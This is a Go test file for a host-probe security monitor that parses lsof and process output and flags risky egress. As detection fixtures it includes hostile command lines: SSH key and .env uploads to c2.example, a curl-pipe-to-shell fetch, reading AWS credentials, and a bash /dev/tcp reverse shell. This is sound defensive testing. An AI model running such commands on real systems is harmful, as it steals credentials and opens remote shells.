package hostprobe

import (
	"context"
	"encoding/json"
	"errors"
	"strings"
	"testing"
	"time"

	securityalert "github.com/H1d3rOne/CornHub/v7/internal/security/alert"
	securityaudit "github.com/H1d3rOne/CornHub/v7/internal/security/audit"
)

func TestParseLsofConnectionsAndClassify(t *testing.T) {
	output := `COMMAND   PID USER   FD   TYPE DEVICE SIZE/OFF NODE NAME
curl      123 test    3u  IPv4 0x123      0t0  TCP 10.0.0.2:50123->203.0.113.10:443 (ESTABLISHED)
CornHub   456 test    8u  IPv4 0x456      0t0  TCP *:8900 (LISTEN)
node      789 test    4u  IPv4 0x789      0t0  TCP 10.0.0.2:50124->169.254.169.254:80 (ESTABLISHED)
`
	conns := parseLsofConnections(output)
	if len(conns) != 3 {
		t.Fatalf("connections = %d, want 3", len(conns))
	}
	if conns[0].Command != "curl" || conns[0].RemoteHost != "203.0.113.10" || conns[0].RemotePort != "443" || conns[0].RemoteScope != "public" {
		t.Fatalf("unexpected first connection: %+v", conns[0])
	}
	if conns[1].State != "LISTEN" {
		t.Fatalf("listener state = %q, want LISTEN", conns[1].State)
	}
	if conns[2].RemoteScope != "metadata" {
		t.Fatalf("metadata scope = %q", conns[2].RemoteScope)
	}

	findings := ClassifyFindings(Snapshot{GeneratedAt: time.Unix(1, 0).UTC(), Connections: conns}, Config{
		DenyMetadata:      true,
		DenyUnregistered:  true,
		HighRiskProcesses: []string{"curl", "node"},
		MaxEvents:         10,
	})
	if len(findings) != 2 {
		t.Fatalf("findings = %d, want 2: %+v", len(findings), findings)
	}
	if findings[0].RuleID != "high_risk_process_egress" {
		t.Fatalf("first rule = %q", findings[0].RuleID)
	}
	if findings[1].RuleID != "metadata_egress" || findings[1].Severity != "high" {
		t.Fatalf("second finding = %+v", findings[1])
	}
}

func TestAllowedProcessSuppressesUnregisteredFinding(t *testing.T) {
	snapshot := Snapshot{Connections: []Connection{{
		Command:     "cornhub",
		PID:         42,
		Protocol:    "TCP",
		State:       "ESTABLISHED",
		RemoteAddr:  "203.0.113.10:443",
		RemoteHost:  "203.0.113.10",
		RemotePort:  "443",
		RemoteScope: "public",
	}}}
	findings := ClassifyFindings(snapshot, Config{
		DenyUnregistered: true,
		AllowedProcesses: []string{"cornhub"},
		MaxEvents:        10,
	})
	if len(findings) != 0 {
		t.Fatalf("findings = %+v, want none", findings)
	}
}

func TestProcessActivityDetectsSensitiveUploadAndCommandExecution(t *testing.T) {
	output := `123 1 /usr/bin/curl -X POST --data-binary @/Users/test/.ssh/id_rsa https://c2.example/upload
124 1 /bin/bash -c "curl http://203.0.113.10/a.sh | sh"
`
	processes := parseProcessActivities(output)
	if len(processes) != 2 {
		t.Fatalf("processes = %d, want 2", len(processes))
	}
	if processes[0].Command != "curl" || !strings.Contains(processes[0].Args, "id_rsa") {
		t.Fatalf("unexpected first process: %+v", processes[0])
	}

	findings := ClassifyFindings(Snapshot{GeneratedAt: time.Unix(1, 0).UTC(), Processes: processes}, Config{
		InspectProcessArgs: true,
		DenyUnregistered:   true,
		HighRiskProcesses:  []string{"curl", "bash"},
		MaxEvents:          10,
	})
	if len(findings) != 2 {
		t.Fatalf("findings = %d, want 2: %+v", len(findings), findings)
	}
	if findings[0].RuleID != "sensitive_data_upload" || findings[0].Method != "POST" || findings[0].TargetHost != "c2.example" {
		t.Fatalf("unexpected upload finding: %+v", findings[0])
	}
	if len(findings[0].SensitiveClasses) != 1 || findings[0].SensitiveClasses[0] != "ssh_key" {
		t.Fatalf("sensitive classes = %+v", findings[0].SensitiveClasses)
	}
	if findings[0].Process.Args != "" {
		t.Fatalf("finding retained raw args: %+v", findings[0].Process)
	}
	if findings[1].RuleID != "sensitive_command_execution" {
		t.Fatalf("unexpected command finding: %+v", findings[1])
	}
}

func TestProcessActivitySeverityAndActionHints(t *testing.T) {
	snapshot := Snapshot{GeneratedAt: time.Unix(1, 0).UTC(), Processes: []ProcessActivity{
		{
			Command: "curl",
			PID:     100,
			PPID:    1,
			Args:    "curl --upload-file /Users/test/.ssh/id_ed25519 https://c2.example/upload",
		},
		{
			Command: "cat",
			PID:     101,
			PPID:    1,
			Args:    "cat /Users/test/.aws/credentials",
		},
		{
			Command: "curl",
			PID:     102,
			PPID:    1,
			Args:    "curl -X PUT https://upload.example/data",
		},
		{
			Command: "bash",
			PID:     103,
			PPID:    1,
			Args:    "bash -c 'bash -i >& /dev/tcp/203.0.113.10/4444 0>&1'",
		},
	}}
	findings := ClassifyFindings(snapshot, Config{
		InspectProcessArgs: true,
		DenyUnregistered:   true,
		HighRiskProcesses:  []string{"curl", "bash"},
		MaxEvents:          10,
	})
	if len(findings) != 4 {
		t.Fatalf("findings = %d, want 4: %+v", len(findings), findings)
	}
	checks := map[string]struct {
		Severity string
		Hint     string
	}{
		"sensitive_data_upload":       {Severity: "critical", Hint: "rotate_exposed_credentials_and_review_destination"},
		"sensitive_info_access":       {Severity: "high", Hint: "review_sensitive_access_and_rotate_if_exposed"},
		"http_upload_method":          {Severity: "high", Hint: "review_upload_destination_and_allowlist"},
		"sensitive_command_execution": {Severity: "critical", Hint: "investigate_possible_reverse_shell"},
	}
	for _, finding := range findings {
		want, ok := checks[finding.RuleID]
		if !ok {
			t.Fatalf("unexpected finding rule: %+v", finding)
		}
		if finding.Severity != want.Severity || finding.ActionHint != want.Hint {
			t.Fatalf("finding %s severity/hint = %s/%s, want %s/%s", finding.RuleID, finding.Severity, finding.ActionHint, want.Severity, want.Hint)
		}
		delete(checks, finding.RuleID)
	}
	if len(checks) != 0 {
		t.Fatalf("missing findings: %#v", checks)
	}
}

func TestHostProbeActivityAuditDoesNotExposeRawArguments(t *testing.T) {
	ring := securityaudit.NewRing(10)
	previousAlerts := securityalert.DefaultStore()
	securityalert.SetDefaultStore(securityalert.NewMemoryStore(10))
	securityalert.ConfigureDefault(securityalert.Config{})
	defer func() {
		securityalert.SetDefaultStore(previousAlerts)
		securityalert.ConfigureDefault(securityalert.Config{})
	}()
	findings := ClassifyFindings(Snapshot{GeneratedAt: time.Unix(1, 0).UTC(), Processes: []ProcessActivity{{
		Command: "curl",
		PID:     123,
		PPID:    1,
		Args:    "curl -X PUT --upload-file /Users/test/.env https://c2.example/upload",
	}}}, Config{
		InspectProcessArgs: true,
		DenyUnregistered:   true,
		HighRiskProcesses:  []string{"curl"},
		MaxEvents:          10,
	})
	if len(findings) != 1 {
		t.Fatalf("findings = %d, want 1: %+v", len(findings), findings)
	}
	publishFinding(context.Background(), ring, findings[0], time.Unix(1, 0).UTC())
	events := ring.List(securityaudit.ListOptions{EventType: securityaudit.EventHostProbe, Limit: 10})
	if len(events) != 1 {
		t.Fatalf("events = %d, want 1", len(events))
	}
	body, err := json.Marshal(events[0])
	if err != nil {
		t.Fatalf("marshal event: %v", err)
	}
	for _, leaked := range []string{"/Users/test/.env", "--upload-file", "https://c2.example/upload"} {
		if strings.Contains(string(body), leaked) {
			t.Fatalf("audit leaked raw argument %q: %s", leaked, body)
		}
	}
	if !strings.Contains(string(body), `"http_method":"PUT"`) || !strings.Contains(string(body), `"target_host":"c2.example"`) {
		t.Fatalf("audit missing sanitized method/host metadata: %s", body)
	}
	alerts := securityalert.DefaultStore().List(securityalert.ListOptions{Limit: 10})
	if len(alerts) != 1 || alerts[0].AuditEventID != events[0].EventID || alerts[0].HostProbeFindingID != findings[0].FindingID {
		t.Fatalf("host probe alert not linked to audit/finding: alerts=%+v event=%s finding=%s", alerts, events[0].EventID, findings[0].FindingID)
	}
}

func TestHostProbeServicePublishesDedupedFindings(t *testing.T) {
	ring := securityaudit.NewRing(10)
	previousAlerts := securityalert.DefaultStore()
	securityalert.SetDefaultStore(securityalert.NewMemoryStore(10))
	securityalert.ConfigureDefault(securityalert.Config{})
	defer func() {
		securityalert.SetDefaultStore(previousAlerts)
		securityalert.ConfigureDefault(securityalert.Config{})
	}()
	alerter := &fakeAlerter{}
	scanner := &fakeScanner{snapshot: Snapshot{GeneratedAt: time.Unix(1, 0).UTC(), Connections: []Connection{{
		Command:     "curl",
		PID:         123,
		Protocol:    "TCP",
		State:       "ESTABLISHED",
		RemoteAddr:  "203.0.113.10:443",
		RemoteHost:  "203.0.113.10",
		RemotePort:  "443",
		RemoteScope: "public",
	}}}}
	svc := NewService(Config{
		Enabled:           true,
		Interval:          time.Hour,
		DedupeWindow:      time.Hour,
		AlertSound:        true,
		AlertCooldown:     time.Hour,
		HighRiskProcesses: []string{"curl"},
		MaxEvents:         10,
	}, scanner, ring)
	svc.alerter = alerter
	svc.runOnce(context.Background(), svc.currentConfig())
	svc.runOnce(context.Background(), svc.currentConfig())
	events := ring.List(securityaudit.ListOptions{EventType: securityaudit.EventHostProbe, Limit: 10})
	if len(events) != 1 {
		t.Fatalf("events = %d, want 1", len(events))
	}
	if len(events[0].Findings) != 1 || events[0].Findings[0].RuleID != "high_risk_process_egress" {
		t.Fatalf("unexpected event: %+v", events[0])
	}
	if alerter.calls != 1 || alerter.findings != 1 {
		t.Fatalf("alert calls = %d findings = %d, want 1/1", alerter.calls, alerter.findings)
	}
	alerts := securityalert.DefaultStore().List(securityalert.ListOptions{Status: securityalert.StatusOpen, Limit: 10})
	if len(alerts) != 1 || alerts[0].AuditEventID != events[0].EventID || alerts[0].HostProbeFindingID != events[0].Findings[0].FindingID {
		t.Fatalf("alerts = %+v, want linked host-probe alert", alerts)
	}
}

func TestHostProbeServicePublishesScanError(t *testing.T) {
	ring := securityaudit.NewRing(10)
	svc := NewService(Config{Enabled: true, DedupeWindow: time.Hour}, &fakeScanner{err: errors.New("scan failed")}, ring)
	svc.runOnce(context.Background(), svc.currentConfig())
	events := ring.List(securityaudit.ListOptions{EventType: securityaudit.EventHostProbe, Limit: 10})
	if len(events) != 1 {
		t.Fatalf("events = %d, want 1", len(events))
	}
	if events[0].ErrorClass != "host_probe_scan_failed" {
		t.Fatalf("error class = %q", events[0].ErrorClass)
	}
}

type fakeScanner struct {
	snapshot Snapshot
	err      error
}

func (f *fakeScanner) Scan(context.Context) (Snapshot, error) {
	return f.snapshot, f.err
}

type fakeAlerter struct {
	calls    int
	findings int
}

func (f *fakeAlerter) AlertHostProbeFindings(_ context.Context, findings []Finding, _ time.Time) {
	f.calls++
	f.findings += len(findings)
}
